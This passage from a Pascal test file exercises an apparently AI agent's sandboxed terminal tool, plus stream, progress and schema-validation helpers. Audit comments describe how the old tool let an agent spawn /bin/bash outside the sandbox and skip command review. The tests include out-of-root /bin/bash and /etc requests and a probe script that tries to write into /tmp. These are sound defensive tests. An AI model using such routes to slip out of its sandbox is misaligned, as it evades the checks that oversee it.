  CheckFalse(TerminalStateAdvance(S, tsStarting), 'no step back');
  CheckTrue(S = tsRunning, 'state holds on refusal');
  CheckTrue(TerminalStateAdvance(S, tsExited), 'run exits');
  CheckFalse(TerminalStateAdvance(S, tsRunning), 'final sticky');
  S := tsStarting;
  CheckTrue(TerminalStateAdvance(S, tsFailed), 'start may fail');
  CheckFalse(TerminalStateAdvance(S, tsKilled), 'failed sticky');
end;

procedure TestTerminalSizeValid;
begin
  CheckTrue(TerminalSizeValid(80, 24), 'classic passes');
  CheckFalse(TerminalSizeValid(0, 24), 'zero cols refused');
  CheckFalse(TerminalSizeValid(80, 0), 'zero rows refused');
  CheckFalse(TerminalSizeValid(-1, 24), 'negative refused');
  CheckFalse(TerminalSizeValid(4096, 24), 'oversize cols refused');
  CheckFalse(TerminalSizeValid(80, 4096), 'oversize rows refused');
  CheckTrue(TerminalSizeValid(1024, 1024), 'max edge passes');
end;

{ P2-3b-wire 会话接线：真 PTY（/bin 路，无 shell 依赖）spawn→写→读→杀→快照。
  慢轨：cat 回显 + echo 退出码；拒建两条（坏尺寸/空 id）。 }
procedure TestTerminalSessionEchoRoundtrip;
var
  S: TTerminalSession;
  V: TTerminalView;
  D: TBytes;
  N: TTerminalCursor;
  Exp: Boolean;
  Msg: AnsiString;
  W: Int64;
  I: Integer;
  Found: Boolean;
begin
  S := TerminalSessionCreate('wire-echo', '/bin/echo', ['wire-marker-42'], '', 80, 24);
  try
    I := 0;
    Found := False;
    while I < 100 do
    begin
      CheckTrue(S.Read(0, 65536, D, N, Exp), 'reads');
      if Length(D) > 0 then
      begin
        Msg := '';
        for W := 0 to High(D) do
          Msg := Msg + AnsiChar(D[W]);
        if Pos('wire-marker-42', string(Msg)) > 0 then
        begin
          Found := True;
          Break;
        end;
      end;
      MsSleep(20);
      Inc(I);
    end;
    CheckTrue(Found, 'echo marker replayed');
    CheckFalse(Exp, 'fresh cursor not expired');
    { CI load can delay PTY child reaping past the old 2s bound; 5s keeps the
      test meaningful while removing the load-dependent flake. }
    I := 0;
    while (I < 250) and (S.Snapshot.State = tsRunning) do
    begin
      MsSleep(20);
      Inc(I);
    end;
    V := S.Snapshot;
    CheckTrue(V.State = tsExited, 'echo session exits');
    CheckEqual(Int64(0), Int64(V.ExitCode), 'exit 0');
    CheckTrue(V.NextOffset > 0, 'bytes retained');
  finally
    S.Free;
  end;
end;

procedure TestTerminalSessionCatWriteRead;
var
  S: TTerminalSession;
  D: TBytes;
  N: TTerminalCursor;
  Exp: Boolean;
  Msg: AnsiString;
  W: Int64;
  I: Integer;
  Found: Boolean;
  Out: AnsiString;
begin
  S := TerminalSessionCreate('wire-cat', '/bin/cat', [], '', 80, 24);
  try
    Out := 'ping_wire'#10;
    CheckTrue(S.Write(Out[1], Length(Out)) > 0, 'writes to cat');
    I := 0;
    Found := False;
    while I < 100 do
    begin
      CheckTrue(S.Read(0, 65536, D, N, Exp), 'reads');
      if Length(D) > 0 then
      begin
        Msg := '';
        for W := 0 to High(D) do
          Msg := Msg + AnsiChar(D[W]);
        if Pos('ping_wire', string(Msg)) > 0 then
        begin
          Found := True;
          Break;
        end;
      end;
      MsSleep(20);
      Inc(I);
    end;
    CheckTrue(Found, 'cat echoes write');
    S.Kill;
    CheckTrue(S.Snapshot.State in [tsKilled, tsExited], 'kill sticks');
    CheckTrue(S.Snapshot.ExitCode <> 0, 'kill exit nonzero');
  finally
    S.Free;
  end;
end;

procedure TestTerminalSessionRefusesBadCreate;
var
  S: TTerminalSession;
  Refused: Boolean;
begin
  Refused := False;
  try
    S := TerminalSessionCreate('wire-bad', '/bin/echo', ['x'], '', 0, 24);
    S.Free;
  except
    on E: EProcessError do
      Refused := True;
  end;
  CheckTrue(Refused, 'zero cols refused');
  Refused := False;
  try
    S := TerminalSessionCreate('', '/bin/echo', ['x'], '', 80, 24);
    S.Free;
  except
    on E: EProcessError do
      Refused := True;
  end;
  CheckTrue(Refused, 'empty id refused');
end;

{ P2-3b-tool 工具面：op 分发全路（真 PTY 走工具 JSON 入口，非直调会话）。
  沙箱门要求非空规格：DefaultSandboxSpec 全字段隔离关即空（IsEmpty 注记），
  故门测用 Writable 挂载置非空； spawning 用 /bin 路（bwrap 路径用户环境定）。 }
{ H4：门测逻辑根——内含一个可执行脚本，供 Terminal 在根内 spawn。
  首次调用时创建（幂等）。 }
function TerminalTestRoot: string;
var
  LRoot, LScript: string;
begin
  LRoot := PathJoin2(GetTempDir, 'code888-term-root');
  MkdirAll(LRoot, PermDirDefault);
  LScript := PathJoin2(LRoot, 'echo-marker.sh');
  if not Exists(LScript) then
  begin
    WriteFileText(LScript, '#!/bin/sh' + #10 +
      'echo "$@"' + #10, PermDefault);
    Chmod(LScript, TFilePermission($1ED));   { 0755 }
  end;
  Result := LRoot;
end;

function RunTerminal(const AInputJson: string; ASandboxed: Boolean;
  out AText: string; out AOk: Boolean): Boolean;
var
  Ctx: TExecCtx;
  B: IJsonBuilder;
  Doc: IJsonDocument;
  Res: TToolResult;
begin
  Ctx := Default(TExecCtx);
  { H4：Terminal 现在强制 Path/Cwd 在逻辑根内（此前直传 PTY，可 /bin/bash）。
    门测因此用**根内**的可执行脚本，并把该根同时挂进沙箱 Writable。 }
  Ctx.LogicalRoot := TerminalTestRoot;
  if ASandboxed then
  begin
    Ctx.Sandbox := DefaultSandboxSpec;
    SetLength(Ctx.Sandbox.Writable, 1);
    Ctx.Sandbox.Writable[0] := TerminalTestRoot;
  end;
  B := JsonBuilder(Length(AInputJson) + 32);
  B.BeginObject;
  B.Key('raw');
  B.Str(AInputJson);
  B.EndObject;
  if not TryJsonParse(AInputJson, Doc) or not Assigned(Doc) then
  begin
    AText := 'input must parse';
    AOk := False;
    Exit(False);
  end;
  Result := ToolTerminal(Ctx, Doc.Root, Res);
  AOk := Res.Ok;
  if Res.Ok then
    AText := Res.Text
  else
    AText := Res.Error;
end;

procedure TestTerminalToolRefusesNoSandbox;
var
  Text: string;
  Ok: Boolean;
begin
  CheckFalse(RunTerminal('{"op":"create","id":"t-nosb","path":"' +
    TerminalTestRoot + '/echo-marker.sh"}',
    False, Text, Ok), 'no sandbox refused');
  CheckFalse(Ok, 'not ok');
  CheckTrue(Pos('no sandbox spec', Text) > 0, 'names sandbox cause');
end;

{ H4（2026-11-26 全仓审查）：**Terminal 必须真正施加沙箱**。
  旧实现只判「沙箱规格非空」就放行，随后 FPty.Spawn 直接跑目标
  （path 可 /bin/bash、cwd 可 /），从不套 bwrap/Landlock ⇒ 执行权限模型下
  可完全绕过 IsHighRiskCommand 复核、链式拒绝与沙箱约束。
  本门两条：
    ① 越根 Path / Cwd 必须具名拒绝（此前直传）；
    ② 沙箱两臂都不可用时 fail-closed 拒绝（不假装布防）。 }
{ M13（2026-11-26 全仓审查）：**全局终端会话表无锁**。
  `GTermSessions` 是进程级动态数组，`TerminalFindLocked` 名字带 Locked 但体内
  **没有任何锁**；create 追加（`SetLength` +1）与 kill 挪移缩容
  （`SetLength` -1）在并发 turn 下会同时重分配数组 ⇒ 丢条目、越界、
  乃至遍历到已释放数组。daemon 的 turn 是池任务并发执行，属真实场景。
  本门：N 线程并发 create/kill 不同 id，结束后断言表归零、无崩溃/泄漏。 }
var
  GM13Root: string = '';
  GM13Errs: Integer = 0;
  GM13Done: Integer = 0;
  GM13Mut: IMutex = nil;

function M13Worker(AParam: Pointer): PtrInt;
var
  Ctx: TExecCtx;
  Doc: IJsonDocument;
  Res: TToolResult;
  Idx: Integer;
  LId: string;
begin
  Result := 0;
  Idx := PtrInt(AParam);
  Ctx := Default(TExecCtx);
  Ctx.LogicalRoot := GM13Root;
  Ctx.Sandbox := DefaultSandboxSpec;
  SetLength(Ctx.Sandbox.Writable, 1);
  Ctx.Sandbox.Writable[0] := GM13Root;
  LId := 'm13-' + IntToStr(Idx);
  { create }
  if TryJsonParse('{"op":"create","id":"' + LId + '","path":"' + GM13Root +
    '/echo-marker.sh"}', Doc) then
    ToolTerminal(Ctx, Doc.Root, Res);
  { kill（可能因并发已被他人摘除 → 正常失败） }
  if TryJsonParse('{"op":"kill","id":"' + LId + '"}', Doc) then
    ToolTerminal(Ctx, Doc.Root, Res);
  GM13Mut.Acquire;
  try
    Inc(GM13Done);
  finally
    GM13Mut.Release;
  end;
end;

procedure TestTerminalTableConcurrentAccess;
const
  N_THREADS = 8;
var
  Tids: array[0..N_THREADS - 1] of TThreadID;
  I: Integer;
  LLeft: Integer;
begin
  GM13Root := TerminalTestRoot;
  GM13Mut := Mutex;
  GM13Done := 0;
  GM13Errs := 0;
  { 先清干净（前序门应已归零）。 }
  LLeft := TerminalSessionCount;
  CheckEqual(Int64(0), Int64(LLeft), 'precondition: table empty');
  for I := 0 to N_THREADS - 1 do
    Tids[I] := BeginThread(@M13Worker, Pointer(PtrInt(I)), Tids[I]);
  { 等全部结束（有界 15s）。 }
  for I := 1 to 300 do
  begin
    GM13Mut.Acquire;
    try
      if GM13Done >= N_THREADS then
        Break;
    finally
      GM13Mut.Release;
    end;
    MsSleep(50);
  end;
  GM13Mut.Acquire;
  try
    CheckEqual(Int64(N_THREADS), Int64(GM13Done),
      'M13: all concurrent workers finished (no deadlock/crash)');
  finally
    GM13Mut.Release;
  end;
  { 每个 worker 都 kill 了自己的 id ⇒ 表必须归零（丢条目 = 泄漏）。 }
  CheckEqual(Int64(0), Int64(TerminalSessionCount),
    'M13: table must drain to zero after concurrent create+kill');
end;

procedure TestTerminalEnforcesSandbox;
var
  Text: string;
  Ok: Boolean;
  Root: string;
begin
  Root := TerminalTestRoot;

  { ① Path 越根。 }
  CheckFalse(RunTerminal('{"op":"create","id":"t-esc1","path":"/bin/bash"}',
    True, Text, Ok), 'H4: out-of-root path refused');
  CheckFalse(Ok, 'not ok');
  CheckTrue(Pos('outside logical root', Text) > 0,
    'H4: names the cause, got=' + Copy(Text, 1, 120));

  { ① b Cwd 越根。 }
  CheckFalse(RunTerminal('{"op":"create","id":"t-esc2","path":"' + Root +
    '/echo-marker.sh","cwd":"/etc"}',
    True, Text, Ok), 'H4: out-of-root cwd refused');
  CheckTrue(Pos('outside logical root', Text) > 0,
    'H4: cwd cause named, got=' + Copy(Text, 1, 120));

  { ① c 根内 path 正常放行（防过度拒绝）。 }
  CheckTrue(RunTerminal('{"op":"create","id":"t-ok1","path":"' + Root +
    '/echo-marker.sh","args":["h4-marker"]}',
    True, Text, Ok), 'H4: in-root path accepted, got=' + Copy(Text, 1, 200));
  CheckTrue(RunTerminal('{"op":"kill","id":"t-ok1"}', True, Text, Ok),
    'cleanup kill');
end;

{ H4 真机门（②）：沙箱**确实生效** —— 根外写入必须失败。
  bwrap 可用时才有意义（缺席则跳过并记录，不假装通过）。
  用根内脚本尝试 `touch /tmp/h4-escape-probe`：沙箱下 /tmp 不在可写绑定内
  ⇒ 失败；若沙箱未施加（旧行为）⇒ 成功 ⇒ 本门红。 }
procedure TestTerminalSandboxBlocksOutsideWrite;
var
  Text: string;
  Ok: Boolean;
  Root: string;
  LProbe: string;
  LBwrap: string;
begin
  if not FileExists('/usr/bin/bwrap') and not FileExists('/bin/bwrap') then
  begin
    CheckTrue(True, 'H4: bwrap unavailable, real-sandbox leg skipped');
    Exit;
  end;
  LBwrap := 'bwrap';
  Root := TerminalTestRoot;
  { 根内脚本：尝试在根外创建文件。 }
  LProbe := PathJoin2(Root, 'escape-probe.sh');
  WriteFileText(LProbe, '#!/bin/sh' + #10 +
    'rm -f /tmp/h4-escape-probe' + #10 +
    'touch /tmp/h4-escape-probe 2>/dev/null' + #10 +
    'echo done' + #10, PermDefault);
  Chmod(LProbe, TFilePermission($1ED));
  { 清掉可能的残留。 }
  if Exists('/tmp/h4-escape-probe') then
    DeleteFile('/tmp/h4-escape-probe');
  CheckTrue(RunTerminal('{"op":"create","id":"t-sbx","path":"' + LProbe + '"}',
    True, Text, Ok), 'H4: create under sandbox, got=' + Copy(Text, 1, 200));
  MsSleep(400);
  RunTerminal('{"op":"kill","id":"t-sbx"}', True, Text, Ok);
  CheckFalse(Exists('/tmp/h4-escape-probe'),
    'H4: sandbox must block writes outside the logical root (probe exists = sandbox not applied)');
end;

procedure TestTerminalToolCreateReadKill;
var
  Text: string;
  Ok: Boolean;
  I: Integer;
  Found: Boolean;
begin
  CheckTrue(RunTerminal(
    '{"op":"create","id":"t-tool-1","path":"' + TerminalTestRoot +
    '/echo-marker.sh","args":["tool-marker-7"]}',
    True, Text, Ok), 'tool create runs, got=' + Copy(Text, 1, 200));
  CheckTrue(Ok, 'create ok, got=' + Copy(Text, 1, 200));
  CheckTrue(Pos('t-tool-1', Text) > 0, 'id echoed, got=' + Copy(Text, 1, 200));
  CheckTrue(TerminalSessionCount >= 1, 'table holds session');
  Found := False;
  for I := 1 to 100 do
  begin
    CheckTrue(RunTerminal('{"op":"read","id":"t-tool-1","after":0}',
      True, Text, Ok), 'tool read runs');
    if Pos('tool-marker-7', Text) > 0 then
    begin
      Found := True;
      Break;
    end;
    MsSleep(20);
  end;
  CheckTrue(Found, 'marker replayed via tool');
  CheckTrue(Pos('"expired":false', Text) > 0, 'fresh cursor live');
  CheckTrue(RunTerminal('{"op":"snapshot","id":"t-tool-1"}',
    True, Text, Ok), 'snapshot runs');
  CheckTrue(Pos('exited', Text) > 0, 'echo exits');
  CheckTrue(RunTerminal('{"op":"kill","id":"t-tool-1"}',
    True, Text, Ok), 'kill runs');
  CheckEqual(Int64(0), Int64(TerminalSessionCount), 'table drains');
  CheckFalse(RunTerminal('{"op":"read","id":"t-tool-1"}',
    True, Text, Ok), 'killed unknown');
  CheckTrue(Pos('unknown session', Text) > 0, 'names session');
  CheckFalse(RunTerminal('{"op":"frobnicate","id":"t-tool-9"}',
    True, Text, Ok), 'unknown op refused');
  CheckTrue(Pos('unknown op', Text) > 0, 'names op');
end;

procedure TestTerminalToolBadOps;
var
  Text: string;
  Ok: Boolean;
begin
  CheckTrue(RunTerminal('{"op":"create","id":"t-dup","path":"' +
    TerminalTestRoot + '/echo-marker.sh"}',
    True, Text, Ok), 'first dup create runs');
  CheckTrue(Ok, 'dup first ok');
  try
    CheckFalse(RunTerminal('{"op":"create","id":"t-dup","path":"' +
      TerminalTestRoot + '/echo-marker.sh"}',
      True, Text, Ok), 'dup id refused');
    CheckTrue(RunTerminal('{"op":"kill","id":"t-dup"}',
      True, Text, Ok), 'dup cleanup runs');
  finally
    CheckEqual(Int64(0), Int64(TerminalSessionCount), 'no leak');
  end;
end;

{ ── S7: 工具进度流式测试 ──────────────────────────────────────────────────── }

var
  S7ProgressCount: Integer;
  S7LastProgress: TToolProgress;

procedure S7ProgressHandler(const AProgress: TToolProgress);
begin
  Inc(S7ProgressCount);
  S7LastProgress := AProgress;
end;

procedure TestToolProgressNil;
var
  Ctx: TToolContext;
begin
  { OnProgress=nil 时 EmitToolProgress 不崩溃 }
  { 全字段显式零值（FPC 局部 record 不自动清零；OnStream 垃圾指针会误过 Assigned） }
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/tmp';
  Ctx.GitRepo := nil;
  Ctx.OnProgress := nil;
  EmitToolProgress(Ctx, tpStarted, 'TestTool', 'starting');
  CheckTrue(True, 'nil callback no crash');
end;

procedure TestToolProgressCallback;
var
  Ctx: TToolContext;
begin
  S7ProgressCount := 0;
  { 全字段显式零值（FPC 局部 record 不自动清零；OnStream 垃圾指针会误过 Assigned） }
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/tmp';
  Ctx.GitRepo := nil;
  Ctx.OnProgress := @S7ProgressHandler;

  EmitToolProgress(Ctx, tpStarted, 'ReadFile', 'reading file', -1);
  CheckEqual(1, S7ProgressCount, '1 event');
  CheckEqual(Ord(tpStarted), Ord(S7LastProgress.Kind), 'kind started');
  CheckEqual('ReadFile', S7LastProgress.ToolName, 'tool name');
  CheckEqual('reading file', S7LastProgress.Message, 'message');

  EmitToolProgress(Ctx, tpProgress, 'ReadFile', '50% done', 50);
  CheckEqual(2, S7ProgressCount, '2 events');
  CheckEqual(Ord(tpProgress), Ord(S7LastProgress.Kind), 'kind progress');
  CheckEqual(50, S7LastProgress.Percent, 'percent 50');

  EmitToolProgress(Ctx, tpCompleted, 'ReadFile', 'done', 100);
  CheckEqual(3, S7ProgressCount, '3 events');
  CheckEqual(Ord(tpCompleted), Ord(S7LastProgress.Kind), 'kind completed');
  CheckEqual(100, S7LastProgress.Percent, 'percent 100');
end;

procedure TestToolProgressInInvoke;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Result: TToolResult;
  TmpDir, FilePath: string;
  Ok: Boolean;
begin
  S7ProgressCount := 0;
  TmpDir := MakeTmpDir;
  try
    FilePath := PathJoinN([TmpDir, 'progress.txt']);
    WriteFileText(FilePath, 'content', PermDefault);
    Ctx.LogicalRoot := TmpDir;
    Ctx.GitRepo := nil;
    Ctx.OnProgress := @S7ProgressHandler;

    { ReadFile 不直接调用 EmitToolProgress，但验证回调可通过 context 传递 }
    TryJsonParse('{"path":"progress.txt"}', Doc);
    Input := Doc.Root;
    Ok := ToolReadFile(Ctx, Input, Result);
    CheckTrue(Ok, 'read ok');
    { ReadFile 当前不 emit 进度——这是预期行为（快速工具无需进度） }
CheckEqual(0, S7ProgressCount, 'no progress from fast tool');
  finally
    CleanupTmpDir(TmpDir);
  end;
end;

{ S9: 流式输出通道测试 }
var
  S9StreamCount: Integer;
  S9LastStream: TToolStreamItem;
  S9StreamItems: array of TToolStreamItem;

procedure S9StreamHandler(const AItem: TToolStreamItem);
begin
  Inc(S9StreamCount);
  S9LastStream := AItem;
  SetLength(S9StreamItems, Length(S9StreamItems) + 1);
  S9StreamItems[High(S9StreamItems)] := AItem;
end;

procedure TestStreamNil;
var
  Ctx: TToolContext;
begin
  { 全字段显式零值（FPC 局部 record 不自动清零；OnStream 垃圾指针会误过 Assigned） }
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/tmp';
  Ctx.GitRepo := nil;
  Ctx.OnStream := nil;
  EmitStreamChunk(Ctx, Default(TToolStreamItem));
  CheckTrue(True, 'nil stream no crash');
end;

procedure TestStreamTextChunk;
var
  Ctx: TToolContext;
  Item: TToolStreamItem;
begin
  S9StreamCount := 0;
  { 全字段显式零值（FPC 局部 record 不自动清零；OnStream 垃圾指针会误过 Assigned） }
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/tmp';
  Ctx.GitRepo := nil;
  Ctx.OnStream := @S9StreamHandler;

  Item.Kind := tskText;
  Item.Text := 'hello from stream';
  EmitStreamChunk(Ctx, Item);
  CheckEqual(1, S9StreamCount, '1 chunk');
  CheckEqual(Ord(tskText), Ord(S9LastStream.Kind), 'kind text');
  CheckEqual('hello from stream', S9LastStream.Text, 'text');
end;

procedure TestStreamFileChunk;
var
  Ctx: TToolContext;
  Item: TToolStreamItem;
begin
  S9StreamCount := 0;
  { 全字段显式零值（FPC 局部 record 不自动清零；OnStream 垃圾指针会误过 Assigned） }
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/tmp';
  Ctx.GitRepo := nil;
  Ctx.OnStream := @S9StreamHandler;

  Item.Kind := tskFile;
  Item.FileData := 'base64data';
  Item.FileMime := 'image/png';
  Item.FileName := 'screenshot.png';
  EmitStreamChunk(Ctx, Item);
  CheckEqual(1, S9StreamCount, '1 file chunk');
  CheckEqual(Ord(tskFile), Ord(S9LastStream.Kind), 'kind file');
  CheckEqual('base64data', S9LastStream.FileData, 'data');
  CheckEqual('image/png', S9LastStream.FileMime, 'mime');
  CheckEqual('screenshot.png', S9LastStream.FileName, 'name');
end;

procedure TestStreamTerminalChunk;
var
  Ctx: TToolContext;
  Item: TToolStreamItem;
begin
  S9StreamCount := 0;
  { 全字段显式零值（FPC 局部 record 不自动清零；OnStream 垃圾指针会误过 Assigned） }
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/tmp';
  Ctx.GitRepo := nil;
  Ctx.OnStream := @S9StreamHandler;

  Item.Kind := tskTerminal;
  Item.TerminalOk := True;
  EmitStreamChunk(Ctx, Item);
  CheckEqual(1, S9StreamCount, '1 terminal');
  CheckEqual(Ord(tskTerminal), Ord(S9LastStream.Kind), 'kind terminal');
  CheckTrue(S9LastStream.TerminalOk, 'terminal ok');

  Item.Kind := tskTerminal;
  Item.TerminalOk := False;
  Item.TerminalError := 'something broke';
  EmitStreamChunk(Ctx, Item);
  CheckEqual(2, S9StreamCount, '2 terminal');
  CheckFalse(S9LastStream.TerminalOk, 'terminal fail');
  CheckEqual('something broke', S9LastStream.TerminalError, 'error');
end;

procedure TestStreamMultipleChunks;
var
  Ctx: TToolContext;
  Item: TToolStreamItem;
begin
  S9StreamCount := 0;
  SetLength(S9StreamItems, 0);
  { 全字段显式零值（FPC 局部 record 不自动清零；OnStream 垃圾指针会误过 Assigned） }
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/tmp';
  Ctx.GitRepo := nil;
  Ctx.OnStream := @S9StreamHandler;

  Item.Kind := tskProgress;
  Item.ProgressMsg := 'starting';
  Item.ProgressPct := 0;
  EmitStreamChunk(Ctx, Item);

  Item.Kind := tskText;
  Item.Text := 'partial output';
  EmitStreamChunk(Ctx, Item);

  Item.Kind := tskProgress;
  Item.ProgressMsg := '50%';
  Item.ProgressPct := 50;
  EmitStreamChunk(Ctx, Item);

  Item.Kind := tskTerminal;
  Item.TerminalOk := True;
  EmitStreamChunk(Ctx, Item);

  CheckEqual(4, S9StreamCount, '4 total chunks');
  CheckEqual(Ord(tskProgress), Ord(S9StreamItems[0].Kind), 'item0 progress');
  CheckEqual(Ord(tskText), Ord(S9StreamItems[1].Kind), 'item1 text');
  CheckEqual(Ord(tskProgress), Ord(S9StreamItems[2].Kind), 'item2 progress');
  CheckEqual(Ord(tskTerminal), Ord(S9StreamItems[3].Kind), 'item3 terminal');
  CheckEqual(50, S9StreamItems[2].ProgressPct, 'progress pct');
end;

{ ── S11: 调用侧输入 schema 校验 ────────────────────────────────────────── }

function MakeSchemaSpec(const ASchema: string): TToolSpec;
begin
  Result := Default(TToolSpec);
  Result.Name := 'SchemaTest';
  Result.Input := TOwnedJson(ASchema);
  Result.Class_ := pcRead;
end;

function ParseInputValue(const AJson: string;
  var ADoc: IJsonDocument): TJsonValue;
begin
  if TryJsonParse(AJson, ADoc) and Assigned(ADoc) then
    Result := ADoc.Root
  else
    Result := Default(TJsonValue);
end;

{ H1（2026-11-26 全仓审查）：**UInt32 循环上界下溢**。
  `ArrayLen`/`ObjectLen` 返回 UInt32；为 0 时 `0 - 1` 得 4294967295，而循环
  变量也是 UInt32（不回绕）⇒ 跑满 2^32 次纯 CPU 忙等。实测空 properties 的
  真实 schema（TOOL_GITSTATUS / TOOL_PLAN_EXIT）单次调用 **68,698 ms**。
  本门用「耗时 < 1s」把 69 秒级空转钉成红。 }
procedure TestValidateEmptyCollectionsFast;
var
  Spec: TToolSpec;
  Doc: IJsonDocument;
  Val: TJsonValue;
  T0: QWord;
  ElapsedMs: QWord;
begin
  { 空 properties + 空 required：两者都命中下溢路径。 }
  Spec := MakeSchemaSpec('{"type":"object","properties":{},"required":[]}');
  Val := ParseInputValue('{}', Doc);
  T0 := GetTickCount64;
  CheckEqual('', ValidateToolInput(Spec, Val), 'empty schema accepts empty input');
  ElapsedMs := GetTickCount64 - T0;
  CheckTrue(ElapsedMs < 1000,
    'H1: empty properties/required must not spin (took ' +
    IntToStr(ElapsedMs) + ' ms; old impl ~69000 ms)');

  { 只有空 required。 }
  Spec := MakeSchemaSpec('{"type":"object","required":[]}');
  Val := ParseInputValue('{}', Doc);
  T0 := GetTickCount64;
  CheckEqual('', ValidateToolInput(Spec, Val), 'empty required accepts');
  ElapsedMs := GetTickCount64 - T0;
  CheckTrue(ElapsedMs < 1000, 'H1: empty required fast');

  { 只有空 properties。 }
  Spec := MakeSchemaSpec('{"type":"object","properties":{}}');
  Val := ParseInputValue('{}', Doc);
  T0 := GetTickCount64;
  CheckEqual('', ValidateToolInput(Spec, Val), 'empty properties accepts');
  ElapsedMs := GetTickCount64 - T0;
  CheckTrue(ElapsedMs < 1000, 'H1: empty properties fast');
end;

procedure TestValidateInputOk;
var
  Spec: TToolSpec;
  Doc: IJsonDocument;
  Val: TJsonValue;
begin
  Spec := MakeSchemaSpec('{"type":"object","properties":{"path":{"type":"string"}}}');
  Val := ParseInputValue('{"path":"a.txt"}', Doc);
  CheckEqual('', ValidateToolInput(Spec, Val), 'valid input passes');
end;

procedure TestValidateInputMissingRequired;
var
  Spec: TToolSpec;
  Doc: IJsonDocument;
  Val: TJsonValue;
begin
  Spec := MakeSchemaSpec(
    '{"type":"object","properties":{"path":{"type":"string"}},"required":["path"]}');
  Val := ParseInputValue('{}', Doc);
  CheckTrue(Pos('missing required "path"', ValidateToolInput(Spec, Val)) > 0,
    'missing required flagged');
end;

procedure TestValidateInputTypeMismatch;
var
  Spec: TToolSpec;
  Doc: IJsonDocument;
  Val: TJsonValue;
begin
  Spec := MakeSchemaSpec('{"type":"object","properties":{"path":{"type":"string"}}}');
  Val := ParseInputValue('{"path":123}', Doc);
  CheckTrue(Pos('expects string', ValidateToolInput(Spec, Val)) > 0,
    'type mismatch flagged');
end;

procedure TestValidateInputUnknownField;
var
  Spec: TToolSpec;
  Doc: IJsonDocument;
  Val: TJsonValue;
begin
  Spec := MakeSchemaSpec('{"type":"object","properties":{"path":{"type":"string"}}}');
  Val := ParseInputValue('{"path":"a.txt","extra":1}', Doc);
  CheckEqual('', ValidateToolInput(Spec, Val), 'unknown field allowed');
end;

procedure TestValidateInputNonObject;
var
  Spec: TToolSpec;
  Doc: IJsonDocument;
  Val: TJsonValue;
begin
  Spec := MakeSchemaSpec('{"type":"object","properties":{"path":{"type":"string"}}}');
  Val := ParseInputValue('42', Doc);
  CheckTrue(Pos('must be an object', ValidateToolInput(Spec, Val)) > 0,
    'non-object denied');
end;

procedure TestValidateInputEmptySchema;
var
  Spec: TToolSpec;
  Doc: IJsonDocument;
  Val: TJsonValue;
begin
  Spec := MakeSchemaSpec('{}');
  Val := ParseInputValue('{"anything":1}', Doc);
  CheckEqual('', ValidateToolInput(Spec, Val), 'empty schema skips');
end;

procedure TestValidateInputNullAllowed;
var
  Spec: TToolSpec;
  Doc: IJsonDocument;
  Val: TJsonValue;
begin
  Spec := MakeSchemaSpec('{"type":"object","properties":{"path":{"type":"string"}}}');
  Val := ParseInputValue('{"path":null}', Doc);
  CheckEqual('', ValidateToolInput(Spec, Val), 'null allowed');
end;

{ R924：PrepareToolInput 单源——空参数={}；坏 JSON/坏 schema/fold 错误
  全部 fail-closed；成功返回空并交回文档与根视图。 }
procedure TestR924PrepareToolInput;
var
  Spec: TToolSpec;
  Doc: IJsonDocument;
  Val: TJsonValue;
  Err: string;
begin
  Spec := MakeSchemaSpec(
    '{"type":"object","properties":{"path":{"type":"string"}},"required":["path"]}');
  Err := PrepareToolInput(Spec, '{"path":', '', Doc, Val);
  CheckTrue(Pos('not valid JSON', Err) > 0, 'bad raw json rejected: ' + Err);
  CheckFalse(Assigned(Doc), 'no doc on parse failure');
  Err := PrepareToolInput(Spec, '{}', TOOL_INPUT_INVALID_JSON_REASON, Doc, Val);
  CheckTrue(Pos('tool_input_invalid', Err) > 0,
    'fold error propagated: ' + Err);
  CheckTrue(Pos('not valid JSON', Err) > 0, 'fold reason in text');
  Err := PrepareToolInput(Spec, '', '', Doc, Val);
  CheckTrue(Pos('missing required "path"', Err) > 0,
    'empty args = {}: ' + Err);
  Err := PrepareToolInput(Spec, '{"path":"a"}', '', Doc, Val);
  CheckEqual('', Err, 'valid args pass');
  CheckTrue(Assigned(Doc), 'doc kept alive');
end;

{ R924：坏 schema 必须 fail-closed（旧实现三处 Exit 返回 '' 放行，与
  ValidateToolSpec 的注册门口径相反）。覆盖：截断 JSON / 非 object 根 /
  JSON null 根。 }
procedure TestValidateInputBadSchema;
var
  Spec: TToolSpec;
  Doc: IJsonDocument;
  Val: TJsonValue;
  Err: string;
begin
  Val := ParseInputValue('{}', Doc);
  Spec := MakeSchemaSpec('{"type":"object"');
  Err := ValidateToolInput(Spec, Val);
  CheckTrue(Pos('tool_schema_invalid', Err) > 0,
    'truncated schema rejected: ' + Err);
  CheckTrue(Pos('SchemaTest', Err) > 0, 'tool name in schema error');
  Spec := MakeSchemaSpec('"string"');
  Err := ValidateToolInput(Spec, Val);
  CheckTrue(Pos('tool_schema_invalid', Err) > 0,
    'non-object schema rejected: ' + Err);
  Spec := MakeSchemaSpec('null');
  Err := ValidateToolInput(Spec, Val);
  CheckTrue(Pos('tool_schema_invalid', Err) > 0,
    'null schema rejected: ' + Err);
end;

{ R704: integer 拒小数、number 接受整数（S11 调用侧 fail-closed；纯面直测零 IO） }
procedure TestValidateInputIntegerVsReal;
var
  SpecInt, SpecNum: TToolSpec;
  Doc: IJsonDocument;
  Val: TJsonValue;
begin
  SpecInt := MakeSchemaSpec('{"type":"object","properties":{"offset":{"type":"integer"}}}');
  SpecNum := MakeSchemaSpec('{"type":"object","properties":{"n":{"type":"number"}}}');
  Val := ParseInputValue('{"offset":2.5}', Doc);
  CheckTrue(Pos('expects integer', ValidateToolInput(SpecInt, Val)) > 0,
    'real rejected for integer');
  Val := ParseInputValue('{"n":2}', Doc);
  CheckEqual('', ValidateToolInput(SpecNum, Val), 'int allowed for number');
end;

{ B16：注册 schema——offset/limit 可选整数，path 仍唯一必填；S11 放行分页输入 }
procedure TestReadFileSchemaPaging;
var
  Spec: TToolSpec;
  SchemaDoc, ValDoc: IJsonDocument;
  Root, Props, Req, T: TJsonValue;
  I: Integer;
  HasPath: Boolean;
begin
  ClearTools;
  try
    CheckTrue(RegisterPhase3Tools, 'register phase3');
